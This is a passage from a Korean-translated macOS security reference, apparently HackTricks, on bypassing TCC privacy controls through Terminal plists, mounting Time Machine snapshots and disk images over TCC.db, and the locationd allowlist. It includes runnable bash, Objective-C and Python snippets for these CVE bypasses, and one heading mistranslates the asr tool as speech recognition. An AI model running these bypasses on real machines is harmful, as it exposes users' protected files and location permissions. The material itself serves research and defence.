    <key>RunCommandAsShell</key>
    <false/>
    <key>name</key>
    <string>exploit</string>
    <key>type</key>
    <string>Window Settings</string>
</dict>
</plist>
```

애플리케이션은 /tmp와 같은 위치에 터미널 스크립트를 작성한 다음 다음과 같은 명령으로 실행할 수 있습니다:

```objectivec
// Write plist in /tmp/tcc.terminal
[...]
NSTask *task = [[NSTask alloc] init];
NSString * exploit_location = @"/tmp/tcc.terminal";
task.launchPath = @"/usr/bin/open";
task.arguments = @[@"-a", @"/System/Applications/Utilities/Terminal.app",
exploit_location]; task.standardOutput = pipe;
[task launch];
```

## <span class="translation-source-anchor" id="by-mounting"></span>마운트를 통해

### <span class="translation-source-anchor" id="cve-2020-9771---mount_apfs-tcc-bypass-and-privilege-escalation"></span>CVE-2020-9771 - mount_apfs TCC 우회 및 권한 상승

**모든 사용자** (권한이 없는 사용자도 포함)는 Time Machine 스냅샷을 생성하고 마운트하여 해당 스냅샷의 **모든 파일에 접근**할 수 있습니다.\
필요한 **유일한 권한**은 사용되는 애플리케이션(예: `Terminal`)에 **전체 디스크 접근 권한** (FDA) (`kTCCServiceSystemPolicyAllfiles`)이 부여되어 있는 것입니다. 이 권한은 관리자가 부여해야 합니다.<sup>[[2]](#references)</sup>

```bash
# Create snapshot
tmutil localsnapshot

# List snapshots
tmutil listlocalsnapshots /
Snapshots for disk /:
com.apple.TimeMachine.2023-05-29-001751.local

# Generate folder to mount it
cd /tmp # I didn it from this folder
mkdir /tmp/snap

# Mount it, "noowners" will mount the folder so the current user can access everything
/sbin/mount_apfs -o noowners -s com.apple.TimeMachine.2023-05-29-001751.local /System/Volumes/Data /tmp/snap

# Access it
ls /tmp/snap/Users/admin_user # This will work
```

자세한 설명은 [**원본 보고서에서 확인할 수 있습니다**](https://theevilbit.github.io/posts/cve_2020_9771/).<sup>[[20]](#references)</sup>

### <span class="translation-source-anchor" id="cve-2021-1784--cve-2021-30808---mount-over-tcc-file"></span>CVE-2021-1784 및 CVE-2021-30808 - TCC 파일 덮어 마운트

TCC 데이터베이스 파일이 보호되어 있더라도 새 TCC.db 파일을 **디렉터리에 덮어 마운트**할 수 있었습니다:

```bash
# CVE-2021-1784
## Mount over Library/Application\ Support/com.apple.TCC
hdiutil attach -owners off -mountpoint Library/Application\ Support/com.apple.TCC test.dmg

# CVE-2021-1784
## Mount over ~/Library
hdiutil attach -readonly -owners off -mountpoint ~/Library /tmp/tmp.dmg
```

```python
# This was the python function to create the dmg
def create_dmg():
    os.system("hdiutil create /tmp/tmp.dmg -size 2m -ov -volname \"tccbypass\" -fs APFS 1>/dev/null")
    os.system("mkdir /tmp/mnt")
    os.system("hdiutil attach -owners off -mountpoint /tmp/mnt /tmp/tmp.dmg 1>/dev/null")
    os.system("mkdir -p /tmp/mnt/Application\ Support/com.apple.TCC/")
    os.system("cp /tmp/TCC.db /tmp/mnt/Application\ Support/com.apple.TCC/TCC.db")
    os.system("hdiutil detach /tmp/mnt 1>/dev/null")
```

[**원본 기술 보고서**](https://theevilbit.github.io/posts/cve-2021-30808/)에서 **전체 익스플로잇**을 확인하세요.<sup>[[21]](#references)</sup>

### CVE-2024-40855

[원본 기술 보고서](https://www.kandji.io/blog/macos-audit-story-part2)에서 설명한 것처럼, 이 CVE는 `diskarbitrationd`를 악용했습니다.<sup>[[16]](#references)</sup>

공개 `DiskArbitration` 프레임워크의 `DADiskMountWithArgumentsCommon` 함수가 보안 검사를 수행했습니다. 하지만 `diskarbitrationd`를 직접 호출해 이를 우회할 수 있었으며, 따라서 경로에 `../` 요소와 심볼릭 링크를 사용할 수 있었습니다.

이로 인해 공격자는 `diskarbitrationd`의 `com.apple.private.security.storage-exempt.heritable` 권한을 이용해 TCC 데이터베이스를 덮어 마운트하는 것을 포함하여, 임의의 위치에 마운트할 수 있었습니다.

### <span class="translation-source-anchor" id="asr"></span>자동 음성 인식

**`/usr/sbin/asr`** 도구를 사용하면 TCC 보호를 우회하여 전체 디스크를 복사하고 다른 위치에 마운트할 수 있었습니다.

### <span class="translation-source-anchor" id="cve-2022-22655---location-services"></span>CVE-2022-22655 - 위치 서비스

위치 서비스는 다른 서비스처럼 TCC 데이터베이스에 **저장되지 않습니다** . 자체 허용 목록을 관리하는 `locationd`가 **`/var/db/locationd/clients.plist`** 에서 이를 관리합니다:<sup>[[4]](#references)</sup>

```bash
# Requires FDA to read
sudo plutil -p /var/db/locationd/clients.plist | head -40
```

각 항목은 클라이언트(번들 ID 또는 실행 파일 경로)를 키로 사용하며, `Authorized`, `BundleId`, `Executable`, `Registered`와 같은 필드를 포함합니다.<sup>[[4]](#references)</sup>

`clients.plist` 파일 자체는 Sandbox/TCC로 보호되므로 루트 권한으로도 편집할 수 없습니다. 하지만 **`/var/db/locationd/` 디렉터리는 마운트로부터 보호되지 않았습니다**. 따라서 루트 권한으로 실행 중인 공격자는 자체 `clients.plist`(자신의 바이너리를 `Authorized`로 표시한 파일)가 포함된 디스크 이미지를 만들고, 이를 디렉터리에 마운트한 다음 `locationd`를 재시작해 위조된 허용 목록을 적용할 수 있었습니다.<sup>[[3]](#references)</sup>

> [!TIP]
> 이는 앞서 살펴본 `hdiutil`/`mount`를 이용한 TCC 우회와 같은 방식입니다. *파일*은 보호되지만 해당 파일이 들어 있는 *디렉터리*는 보호되지 않으므로, 파일 대신 디렉터리 전체를 교체하는 것입니다.

## <span class="translation-source-anchor" id="by-startup-apps"></span>시동 앱 기준


{{#ref}}
../../../../macos-auto-start-locations.md
{{#endref}}

## <span class="translation-source-anchor" id="by-grep"></span>grep 기준

파일이 이메일, 전화번호, 메시지와 같은 민감한 정보를 보호되지 않는 위치에 저장하는 경우가 여러 번 있습니다(Apple에서는 이를 취약점으로 간주합니다).

<figure><img src="../../../../../images/image (474).png" alt=""><figcaption></figcaption></figure>

## <span class="translation-source-anchor" id="synthetic-clicks"></span>가짜 클릭

이 방법은 더 이상 작동하지 않지만, [**과거에는 작동했습니다**](https://twitter.com/noarfromspace/status/639125916233416704/photo/1)**:**

<figure><img src="../../../../../images/image (29).png" alt=""><figcaption></figcaption></figure>

[**CoreGraphics 이벤트**](https://objectivebythesea.org/v2/talks/OBTS_v2_Wardle.pdf)를 이용하는 또 다른 방법:<sup>[[17]](#references)</sup>

<figure><img src="../../../../../images/image (30).png" alt="" width="563"><figcaption></figcaption></figure>



## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [CVE-2020–9934: macOS 투명성, 동의 및 제어(TCC) 프레임워크 우회](https://medium.com/@mattshockl/cve-2020-9934-bypassing-the-os-x-transparency-consent-and-control-tcc-framework-for-4e14806f1de8)
- [2] [우연과 의도에 의한 macOS TCC 사용자 개인정보 보호 우회](https://www.sentinelone.com/labs/bypassing-macos-tcc-user-privacy-protections-by-accident-and-design/)
- [3] [CVE-2022-22655 - TCC 위치 서비스 우회(최초 보고서)](https://theevilbit.github.io/posts/cve-2022-22655/)
- [4] [카르멘 산디에고는 도대체 어디에 있을까: macOS 위치 서비스 악용](https://slyd0g.medium.com/where-in-the-world-is-carmen-sandiego-abusing-location-services-on-macos-10e9f4eefb71)
- [5] [Jamf Threat Labs - CVE-2024-44131: TCC 우회로 iCloud 데이터 탈취](https://www.jamf.com/blog/tcc-bypass-steals-data-from-icloud/)
- [6] [SQLite - `test_sqllog.c`(SQLITE_ENABLE_SQLLOG 환경 변수)](https://github.com/sqlite/sqlite/blob/master/src/test_sqllog.c)
- [7] [Apple - DYLD 환경 변수 허용 권한](https://developer.apple.com/documentation/bundleresources/entitlements/com.apple.security.cs.allow-dyld-environment-variables)
- [8] [The Eclectic Light Company - 공증: 강화된 런타임](https://eclecticlight.co/2021/01/07/notarization-the-hardened-runtime/)
- [9] [XCSSET 악성코드에서 발견된 제로데이 TCC 우회](https://www.jamf.com/blog/zero-day-tcc-bypass-discovered-in-xcsset-malware/)
- [10] [OBTS v5.0: "Mac에서 일어난 일은 Apple의 iCloud에 남는다?"! - Wojciech Regula](https://www.youtube.com/watch?v=_6e2LhmxVc0)
- [11] [새로운 macOS 취약점 "powerdir", 사용자 데이터에 대한 무단 접근으로 이어질 수 있어](https://www.microsoft.com/en-us/security/blog/2022/01/10/new-macos-vulnerability-powerdir-could-lead-to-unauthorized-user-data-access/)
- [12] [홈 디렉터리를 변경해 TCC 우회하기(CVE-2020-27937)](https://wojciechregula.blog/post/change-home-directory-and-bypass-tcc-aka-cve-2020-27937/)
- [13] [음악을 재생하고 TCC 우회하기(일명 CVE-2020-29621)](https://wojciechregula.blog/post/play-the-music-and-bypass-tcc-aka-cve-2020-29621/)
- [14] [(파이어)폭스를 털어먹는 방법](https://wojciechregula.blog/post/how-to-rob-a-firefox/)
- [15] [CVE-2023-26818 - macOS에서 Telegram으로 TCC 우회하기](https://danrevah.github.io/2023/05/15/CVE-2023-26818-Bypass-TCC-with-Telegram/)
- [16] [Kandji - Apple 취약점 파헤치기: diskarbitrationd 및 storagekitd 감사 2부](https://www.kandji.io/blog/macos-audit-story-part2)
- [17] [Patrick Wardle - Objective by the Sea v2.0: 합성 클릭 및 CoreGraphics 이벤트 탭](https://objectivebythesea.org/v2/talks/OBTS_v2_Wardle.pdf)
- [18] [breakpointHQ/TCC-ClickJacking - 개념 증명](https://github.com/breakpointHQ/TCC-ClickJacking)
- [19] [Stack Overflow - OS X에서 환경 변수 설정하기](https://stackoverflow.com/questions/135688/setting-environment-variables-on-os-x/3756686#3756686)
- [20] [theevilbit - CVE-2020-9771: mount_apfs를 이용한 TCC 우회 및 권한 상승](https://theevilbit.github.io/posts/cve_2020_9771/)
- [21] [theevilbit - CVE-2021-30808: TCC 데이터베이스를 덮어써 TCC 우회하기](https://theevilbit.github.io/posts/cve-2021-30808/)
- [22] [macOS 개인정보 보호 메커니즘을 우회하는 20가지 이상의 방법](https://www.youtube.com/watch?v=W9GxnP8c8FU)
- [23] [TCC를 상대로 한 압승 - MacOS 개인정보 보호 메커니즘을 우회하는 20가지 이상의 새로운 방법](https://www.youtube.com/watch?v=a9hsxPdRxsY)
- [24] [Spotlight에서 Apple Intelligence까지 — 제로데이 취약점을 악용해 macOS AI의 기반이 되는 데이터를 탈취하기](https://objective-see.org/blog/blog_0x81.html)
{{#include ../../../../../banners/hacktricks-training.md}}
